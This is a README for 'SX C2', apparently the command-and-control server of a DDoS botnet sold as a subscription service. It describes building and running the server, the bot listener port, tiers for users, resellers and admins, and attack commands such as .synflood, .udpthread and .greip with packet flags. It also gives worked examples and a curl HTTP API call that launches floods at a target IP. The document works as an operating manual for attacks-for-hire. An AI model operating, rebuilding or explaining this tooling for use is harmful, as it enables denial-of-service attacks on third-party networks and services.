# SX C2 — Server (CNC)

The central C2 server written in **Go**. Runs three parallel services: bot listener, admin/client listener, and HTTP API.

---

## File Reference

| File | Purpose |
|------|---------|
| `main.go` | Entry point — load config, init DB, start goroutines |
| `admin.go` | Login flow, captcha, dashboard, command panel |
| `database.go` | SQLite — user CRUD, attack log |
| `workers.go` | Live title bar — pushes to all sessions every second |
| `colors.go` | ANSI color constants, ASCII banner, UI helper functions |
| `attacks.go` | Parse and validate attack commands from panel |
| `methods.go` | Attack method definitions and allowed flags |
| `api.go` | HTTP REST API on port 81 |
| `master.go` | TCP listener port 666 (admin / client) |
| `slaves.go` | TCP listener port 1995 (bots) |
| `list.go` | In-memory bot map and session map |
| `reader.go` | Terminal readline with command history |
| `config.go` | TOML config parser |
| `functions.go` | Shared utility functions |

---

## Requirements

```bash
# Go 1.21+
go version

# gcc + SQLite dev headers (required for go-sqlite3 CGO build)
apt-get install -y gcc libsqlite3-dev
```

---

## Build

### Using setup script (recommended)
```bash
cd cnc
chmod +x setup.sh
./setup.sh
```

### Manual
```bash
cd cnc
go mod tidy
go build -ldflags "-s -w" -o sx-c2 .
```

---

## Run

```bash
cd cnc
./sx-c2
```

First-run output:
```
SX C2 v1.0 — starting...
 Success  User inserted! ('root':'a3f9b2c1d4e5f6a7')
```

The root password is **randomly generated** and printed **once only**. Save it immediately.

---

## Configuration — `assets/server.toml`

```toml
[templates.server]
protocol = "tcp"
listener = ":666"           # admin/client port — change if needed

[templates.slaves]
protocol = "tcp"
listener = ":1995"          # bot listener port — change if needed

[templates.database]
local = "./assets/data.sql" # SQLite file path

[templates.database.defaults]
maxtime     = 120           # max attack duration (seconds) for new users
cooldown    = 60            # cooldown between attacks (seconds)
max_daily   = 100           # max daily attacks
concurrents = 1             # simultaneous attacks allowed per user
admin       = false         # new users are not admin by default
api         = false         # new users have no API access by default

[templates.api]
listener = "0.0.0.0:81"    # HTTP API port
tls      = false            # set true if using HTTPS
key      = "templates/api.key"
cert     = "templates/api.cert"

[templates.attacks]
maximum_ongoing = 50        # global cap on simultaneous attacks
```

**Key things to change:**
- Port numbers (use non-default ports in production)
- `maximum_ongoing` based on bot count
- `maxtime` and `cooldown` based on your service tiers

---

## Login Flow

Exact sequence when a client connects:

```
1. TCP connection established
2. ASCII banner displayed
3. Captcha displayed (6 random chars, 5 min validity)

   ┌─────────────────────────────┐
   │  Captcha: xK9mP2           │
   └─────────────────────────────┘
   captcha: _

4. username: _
5. password: _ (masked with *)
6. If NewUser flag set → forced password change
7. Expiry check — if expired → rejected with message
8. Dashboard shown + prompt ready
```

---

## Terminal Title Bar (Live)

Pushed to every active session every second via `workers.go`:

```
SX C2 | Bots: 1247 | Slots: 1/50 | Attacks: 3/100 | Expires: 29d 11h
```

| Field | Description |
|-------|-------------|
| `Bots` | Currently connected bots |
| `Slots` | Active global attacks / maximum cap |
| `Attacks` | This user's daily attacks / their daily limit |
| `Expires` | Days and hours until subscription ends |

When attacks are globally disabled by admin:
```
SX C2 | Bots: 1247 | Slots: 1/50 | Attacks: 3/100 | Expires: 29d 11h | [LOCKED]
```

---

## Panel Commands

### General (all users)

| Command | Description |
|---------|-------------|
| `help` | List available commands |
| `methods` | List attack methods and syntax |
| `ongoing` | Show currently running attacks (table) |
| `bots` | Total connected bots |
| `clear` | Clear terminal and redraw dashboard |

### Attack Commands

```
.synflood  <ip> <seconds> [flags]
.udpthread <ip> <seconds> [flags]
.ackflood  <ip> <seconds> [flags]
.ppsflood  <ip> <seconds> [flags]
.sackflood <ip> <seconds> [flags]
.tcpsocket <ip> <seconds> [flags]
.tcpstream <ip> <seconds> [flags]
.stdhex    <ip> <seconds> [flags]
.vseflood  <ip> <seconds> [flags]
.greip     <ip> <seconds> [flags]
.tcpwra    <ip> <seconds> [flags]
.stomp     <ip> <seconds> [flags]
```

**Optional flags:**
```
dport=<n>     destination port
sport=<n>     source port (randomized if 0)
len=<n>       payload size in bytes
ttl=<n>       IP TTL value
tos=<n>       type of service
rand=<0|1>    randomize payload
syn=<0|1>     SYN flag
ack=<0|1>     ACK flag
psh=<0|1>     PSH flag
rst=<0|1>     RST flag
fin=<0|1>     FIN flag
conns=<n>     concurrent connections per bot
seqnum=<n>    TCP sequence number
```

**Examples:**
```bash
.synflood 192.168.1.1 60
.udpthread 10.0.0.1 120 dport=53 len=1024
.tcpsocket 1.2.3.4 30 conns=10 dport=80
.sackflood 5.6.7.8 60 dport=443 ack=1
```

### Admin Commands

**User management:**
```bash
create <username> <password> <days>   # create user
create                                 # interactive mode (prompts for input)
remove <username>                      # delete user
users                                  # list all users with full details
```

**Per-user settings:**
```bash
days      <n> <username>    # set expiry (n days from now)
maxtime   <s> <username>    # max attack duration in seconds
cooldown  <s> <username>    # cooldown between attacks in seconds
max_daily <n> <username>    # max attacks per day
```

**Permission flags:**
```bash
admin    <true|false> <username>    # grant/revoke admin
reseller <true|false> <username>    # grant/revoke reseller
api      <true|false> <username>    # grant/revoke HTTP API access
```

**System control:**
```bash
attacks enable                      # enable attacks globally
attacks disable                     # disable all attacks globally
attacks global <n>                  # change global concurrent cap
attacks reset_user <username>       # clear a user's attack log

sessions                            # list all active sessions (IP, user, admin)
broadcast <message>                 # send message to all online users
```

---

## HTTP API

Port `81`. Only users with `api = true` can use it.

**Endpoint:**
```
GET /attack
```

**Parameters:**
```
user=<username>
password=<password>
target=<ip>
duration=<seconds>
method=<method_name>
[optional attack flags: dport=80, len=1024, etc.]
```

**Example:**
```bash
curl "http://1.2.3.4:81/attack?user=apiuser&password=pass123&target=10.0.0.1&duration=60&method=synflood&dport=80"
```

**Success response:**
```json
{
  "success": true,
  "target": "10.0.0.1",
  "duration": "60",
  "method": "synflood",
  "flags": {"dport": "80"}
}
```

**Error response:**
```json
{
  "success": false,
  "error": "you don't have api access"
}
```

---

## Database Schema

SQLite at `assets/data.sql`. Auto-created on first run.

**Table `users`:**

| Column | Type | Description |
|--------|------|-------------|
| `id` | INTEGER | auto increment primary key |
| `username` | TEXT | unique login name |
| `password` | TEXT | plaintext password |
| `admin` | INTEGER | 0 = no, 1 = yes |
| `reseller` | INTEGER | 0 = no, 1 = yes |
| `newuser` | INTEGER | 1 = must change password on login |
| `api` | INTEGER | HTTP API access |
| `maxtime` | INTEGER | max attack duration (seconds) |
| `cooldown` | INTEGER | cooldown between attacks (seconds) |
| `conns` | INTEGER | allowed simultaneous attacks |
| `max_daily` | INTEGER | max attacks per day |
| `expiry` | INTEGER | Unix timestamp — subscription end |

**Table `attacks`:**

| Column | Type | Description |
|--------|------|-------------|
| `target` | TEXT | destination IP |
| `duration` | INTEGER | duration in seconds |
| `flags` | TEXT | flags used (JSON string) |
| `sent` | INTEGER | Unix timestamp when sent |
| `finish` | INTEGER | Unix timestamp when attack ends |
| `user` | TEXT | username who sent it |
| `devices` | INTEGER | number of bots that received it |

---

## Reseller Permissions

Users with `reseller = true` can:
- Use `create` to create new users
- Grant/revoke API access to users they created

Resellers **cannot**:
- Delete users
- Change `admin`, `cooldown`, `maxtime`, `expiry` for others
- View sessions list
- Control global attack state

---

## Troubleshooting

| Issue | Cause | Fix |
|-------|-------|-----|
| `go-sqlite3: build failed` | gcc not installed | `apt install gcc libsqlite3-dev` |
| Port 666 permission denied | not running as root | `sudo ./sx-c2` or change to port >1024 |
| Root password lost | only printed once | `sqlite3 assets/data.sql "SELECT username,password FROM users;"` |
| Bots not connecting | port 1995 blocked | `ufw allow 1995/tcp` |
| `undefined: Box` etc | admin.go compile error | run `go build ./...` to see full error |
